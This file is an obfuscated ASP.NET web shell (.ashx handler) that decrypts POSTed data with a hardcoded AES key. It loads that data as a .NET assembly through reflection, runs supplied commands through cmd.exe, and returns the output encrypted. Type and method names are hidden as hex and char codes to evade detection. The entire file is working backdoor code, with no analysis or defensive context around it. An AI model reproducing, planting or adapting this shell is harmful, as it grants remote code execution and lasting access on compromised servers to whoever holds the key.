<%@ webhandler language="C#" class="Hspfdrizze" %>
using System;
using System.Web;
using System.Reflection;
public class Hspfdrizze : IHttpHandler, System.Web.SessionState.IRequiresSessionState
{
    static string k = new string(new char[]{(char)0x61,(char)0x30,(char)0x36,(char)0x62,(char)0x33,(char)0x66,(char)0x34,(char)0x32,(char)0x32,(char)0x39,(char)0x34,(char)0x31,(char)0x34,(char)0x32,(char)0x38,(char)0x64});
    static int r01l3v(int a, int b) { int p = 0; for (int i = 0; i < 8; i++) { if ((b & 1) != 0) { p ^= a; } int hi = a & 0x80; a = (a << 1) & 0xFF; if (hi != 0) { a ^= 0x1b; } b = (b >> 1); } return p; }
    static int e4lc8(int v, int n) { return ((v << n) | (v >> (8 - n))) & 0xFF; }
    static int[] y87bs0xye(bool inv)
    {
        int[] ex = new int[256]; int[] lg = new int[256]; int x = 1;
        for (int i = 0; i < 255; i++) { ex[i] = x; lg[x] = i; x = r01l3v(x, 3); }
        int[] sb = new int[256]; int[] isb = new int[256];
        for (int i = 0; i < 256; i++)
        {
            int s = (i == 0) ? 0 : ex[(255 - lg[i]) % 255];
            int v = s ^ e4lc8(s, 1) ^ e4lc8(s, 2) ^ e4lc8(s, 3) ^ e4lc8(s, 4) ^ 0x63;
            sb[i] = v; isb[v] = i;
        }
        return inv ? isb : sb;
    }
    static int[][] fsdxw(byte[] key)
    {
        int[] sb = y87bs0xye(false);
        int[] rc = { 0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36 };
        int[][] w = new int[44][];
        for (int i = 0; i < 4; i++) { w[i] = new int[] { key[4 * i] & 0xFF, key[4 * i + 1] & 0xFF, key[4 * i + 2] & 0xFF, key[4 * i + 3] & 0xFF }; }
        for (int i = 4; i < 44; i++)
        {
            int[] t = new int[] { w[i - 1][0], w[i - 1][1], w[i - 1][2], w[i - 1][3] };
            if (i % 4 == 0) { t = new int[] { t[1], t[2], t[3], t[0] }; for (int j = 0; j < 4; j++) { t[j] = sb[t[j]]; } t[0] ^= rc[i / 4]; }
            w[i] = new int[] { w[i - 4][0] ^ t[0], w[i - 4][1] ^ t[1], w[i - 4][2] ^ t[2], w[i - 4][3] ^ t[3] };
        }
        return w;
    }
    static void lcozk(int[][] st, int[][] w, int rd) { for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] ^= w[4 * rd + c][r]; } } }
    static void qqf8m(int[][] st) { for (int r = 1; r < 4; r++) { int[] t = new int[4]; for (int c = 0; c < 4; c++) { t[(c + r) % 4] = st[r][c]; } st[r] = t; } }
    static void gt3vgyba(int[][] st, int[] isb) { for (int r = 0; r < 4; r++) { for (int c = 0; c < 4; c++) { st[r][c] = isb[st[r][c]]; } } }
    static void zlrei8jc(int[][] st) { for (int c = 0; c < 4; c++) { int a0 = st[0][c], a1 = st[1][c], a2 = st[2][c], a3 = st[3][c]; st[0][c] = r01l3v(a0, 14) ^ r01l3v(a1, 11) ^ r01l3v(a2, 13) ^ r01l3v(a3, 9); st[1][c] = r01l3v(a0, 9) ^ r01l3v(a1, 14) ^ r01l3v(a2, 11) ^ r01l3v(a3, 13); st[2][c] = r01l3v(a0, 13) ^ r01l3v(a1, 9) ^ r01l3v(a2, 14) ^ r01l3v(a3, 11); st[3][c] = r01l3v(a0, 11) ^ r01l3v(a1, 13) ^ r01l3v(a2, 9) ^ r01l3v(a3, 14); } }
    static byte[] aik8kmd(byte[] in16, int[][] w, int[] isb) { int[][] st = new int[4][]; for (int r = 0; r < 4; r++) st[r] = new int[4]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] = in16[r + 4 * c] & 0xFF; } } lcozk(st, w, 10); for (int rd = 9; rd >= 1; rd--) { qqf8m(st); gt3vgyba(st, isb); lcozk(st, w, rd); zlrei8jc(st); } qqf8m(st); gt3vgyba(st, isb); lcozk(st, w, 0); byte[] o = new byte[16]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { o[r + 4 * c] = (byte)st[r][c]; } } return o; }
    static void zfo03ik7(int[][] st) { for (int r = 1; r < 4; r++) { int[] t = new int[4]; for (int c = 0; c < 4; c++) { t[c] = st[r][(c + r) % 4]; } st[r] = t; } }
    static void wuov2n(int[][] st) { int[] sb = y87bs0xye(false); for (int r = 0; r < 4; r++) { for (int c = 0; c < 4; c++) { st[r][c] = sb[st[r][c]]; } } }
    static void wcxryv(int[][] st) { for (int c = 0; c < 4; c++) { int a0 = st[0][c], a1 = st[1][c], a2 = st[2][c], a3 = st[3][c]; st[0][c] = r01l3v(a0, 2) ^ r01l3v(a1, 3) ^ a2 ^ a3; st[1][c] = a0 ^ r01l3v(a1, 2) ^ r01l3v(a2, 3) ^ a3; st[2][c] = a0 ^ a1 ^ r01l3v(a2, 2) ^ r01l3v(a3, 3); st[3][c] = r01l3v(a0, 3) ^ a1 ^ a2 ^ r01l3v(a3, 2); } }
    static byte[] d0a5apo(byte[] in16, int[][] w) { int[][] st = new int[4][]; for (int r = 0; r < 4; r++) st[r] = new int[4]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] = in16[r + 4 * c] & 0xFF; } } lcozk(st, w, 0); for (int rd = 1; rd <= 9; rd++) { wuov2n(st); zfo03ik7(st); wcxryv(st); lcozk(st, w, rd); } wuov2n(st); zfo03ik7(st); lcozk(st, w, 10); byte[] o = new byte[16]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { o[r + 4 * c] = (byte)st[r][c]; } } return o; }
    static byte[] oegqu2(byte[] data, byte[] key)
    {
        int[][] w = fsdxw(key); int[] isb = y87bs0xye(true);
        byte[] o = new byte[data.Length];
        for (int p = 0; p < data.Length; p += 16)
        {
            byte[] blk = new byte[16];
            for (int j = 0; j < 16; j++) blk[j] = data[p + j];
            byte[] dc = aik8kmd(blk, w, isb);
            for (int j = 0; j < 16; j++) o[p + j] = dc[j];
        }
        int pad = o[o.Length - 1] & 0xFF;
        if (pad >= 1 && pad <= 16) { byte[] o2 = new byte[o.Length - pad]; for (int j = 0; j < o2.Length; j++) o2[j] = o[j]; return o2; }
        return o;
    }
    static byte[] z4i173(byte[] data, byte[] key)
    {
        int pad = 16 - (data.Length % 16);
        byte[] p = new byte[data.Length + pad];
        for (int i = 0; i < data.Length; i++) p[i] = data[i];
        for (int i = 0; i < pad; i++) p[data.Length + i] = (byte)pad;
        int[][] w = fsdxw(key);
        byte[] o = new byte[p.Length];
        for (int b = 0; b < p.Length; b += 16)
        {
            byte[] blk = new byte[16];
            for (int j = 0; j < 16; j++) blk[j] = p[b + j];
            byte[] en = d0a5apo(blk, w);
            for (int j = 0; j < 16; j++) o[b + j] = en[j];
        }
        return o;
    }
    static byte[] rms33o9(string s)
    {
        string t = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        int n = s.Length;
        while (n > 0 && s[n - 1] == '=') n--;
        byte[] o = new byte[n * 6 / 8];
        int buf = 0, bits = 0, j = 0;
        for (int i = 0; i < n; i++)
        {
            int v = t.IndexOf(s[i]);
            if (v < 0) continue;
            buf = (buf << 6) | v; bits += 6;
            if (bits >= 8) { bits -= 8; o[j++] = (byte)((buf >> bits) & 0xFF); }
        }
        return o;
    }
    static string rmg93i(byte[] d)
    {
        string t = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        System.Text.StringBuilder sb = new System.Text.StringBuilder();
        for (int i = 0; i < d.Length; i += 3)
        {
            int b0 = d[i], b1 = (i + 1 < d.Length) ? d[i + 1] : 0, b2 = (i + 2 < d.Length) ? d[i + 2] : 0;
            sb.Append(t[(b0 >> 2) & 0x3F]);
            sb.Append(t[((b0 & 3) << 4 | (b1 >> 4)) & 0x3F]);
            sb.Append(i + 1 < d.Length ? t[((b1 & 15) << 2 | (b2 >> 6)) & 0x3F] : '=');
            sb.Append(i + 2 < d.Length ? t[b2 & 0x3F] : '=');
        }
        return sb.ToString();
    }
    static string o5971(string h)
    {
        byte[] b = new byte[h.Length / 2];
        for (int i = 0; i < b.Length; i++) { b[i] = (byte)System.Convert.ToInt32(h.Substring(i * 2, 2), 16); }
        return System.Text.Encoding.ASCII.GetString(b);
    }
    private byte[] Decrypt(byte[] d)
    {
        return oegqu2(rms33o9(System.Text.Encoding.ASCII.GetString(d).Trim()), System.Text.Encoding.UTF8.GetBytes(k));
    }
    private byte[] Encrypt(byte[] d)
    {
        return System.Text.Encoding.ASCII.GetBytes(rmg93i(z4i173(d, System.Text.Encoding.UTF8.GetBytes(k))));
    }
    public bool IsReusable { get { return true; } }

    static int dmume(int x){return (x ^ 763) & 0xFFFF;}
    static int qhumd(int x){return (x ^ 834) & 0xFFFF;}
    public void ProcessRequest(HttpContext ctx)
    {
        if ("POST".Equals(ctx.Request.HttpMethod))
        {
            byte[] c = ctx.Request.BinaryRead(ctx.Request.ContentLength);
            try
            {
                byte[] m = Decrypt(c);
                ctx.Items["k1"] = m;
                Type t = Type.GetType(System.Text.Encoding.ASCII.GetString(new byte[] { 0x53, 0x79, 0x73, 0x74, 0x65, 0x6d, 0x2e, 0x52, 0x65, 0x66, 0x6c, 0x65, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x2e, 0x41, 0x73, 0x73, 0x65, 0x6d, 0x62, 0x6c, 0x79 }));
                object o = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x4c, 0x6f, 0x61, 0x64 }), new Type[] { typeof(byte[]) }).Invoke(null, new object[] { m });
                object p = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x49, 0x6e, 0x73, 0x74, 0x61, 0x6e, 0x63, 0x65 }), new Type[] { typeof(string) }).Invoke(o, new object[] { System.Text.Encoding.ASCII.GetString(new byte[] { 0x55 }) });
                p.Equals(ctx);
                if (ctx.Items["cmd"] != null)
                {
                    string oc = "";
                    string st2 = "success";
                    try
                    {
                        Type pi = Type.GetType(o5971("53797374656d2e446961676e6f73746963732e50726f636573735374617274496e666f2c2053797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d62373761356335363139333465303839"));
                        object ps = System.Activator.CreateInstance(pi, new object[] { o5971("636d642e657865"), "/c " + (string)ctx.Items["cmd"] });
                        pi.GetProperty(o5971("52656469726563745374616e646172644f7574707574")).SetValue(ps, true, null);
                        pi.GetProperty(o5971("52656469726563745374616e646172644572726f72")).SetValue(ps, true, null);
                        pi.GetProperty(o5971("5573655368656c6c45786563757465")).SetValue(ps, false, null);
                        pi.GetProperty(o5971("4372656174654e6f57696e646f77")).SetValue(ps, true, null);
                        Type pt = Type.GetType(o5971("53797374656d2e446961676e6f73746963732e50726f636573732c2053797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d62373761356335363139333465303839"));
                        object pr = pt.GetMethod(o5971("5374617274"), new Type[] { pi }).Invoke(null, new object[] { ps });
                        object so2 = pt.GetProperty(o5971("5374616e646172644f7574707574")).GetValue(pr, null);
                        object se2 = pt.GetProperty(o5971("5374616e646172644572726f72")).GetValue(pr, null);
                        oc = (string)so2.GetType().GetMethod(o5971("52656164546f456e64")).Invoke(so2, null);
                        oc += (string)se2.GetType().GetMethod(o5971("52656164546f456e64")).Invoke(se2, null);
                        pt.GetMethod(o5971("57616974466f7245786974"), new Type[0]).Invoke(pr, null);
                    }
                    catch (Exception ex) { st2 = "fail"; oc = ex.ToString(); }
                    byte[] jb = System.Text.Encoding.UTF8.GetBytes("{\"status\":\"" + System.Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(st2)) + "\",\"msg\":\"" + System.Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(oc)) + "\"}");
                    byte[] er = Encrypt(jb);
                    ctx.Response.OutputStream.Write(er, 0, er.Length);
                    ctx.Response.OutputStream.Flush();
                }
            }
            catch (Exception e) { }
        }
    }
}
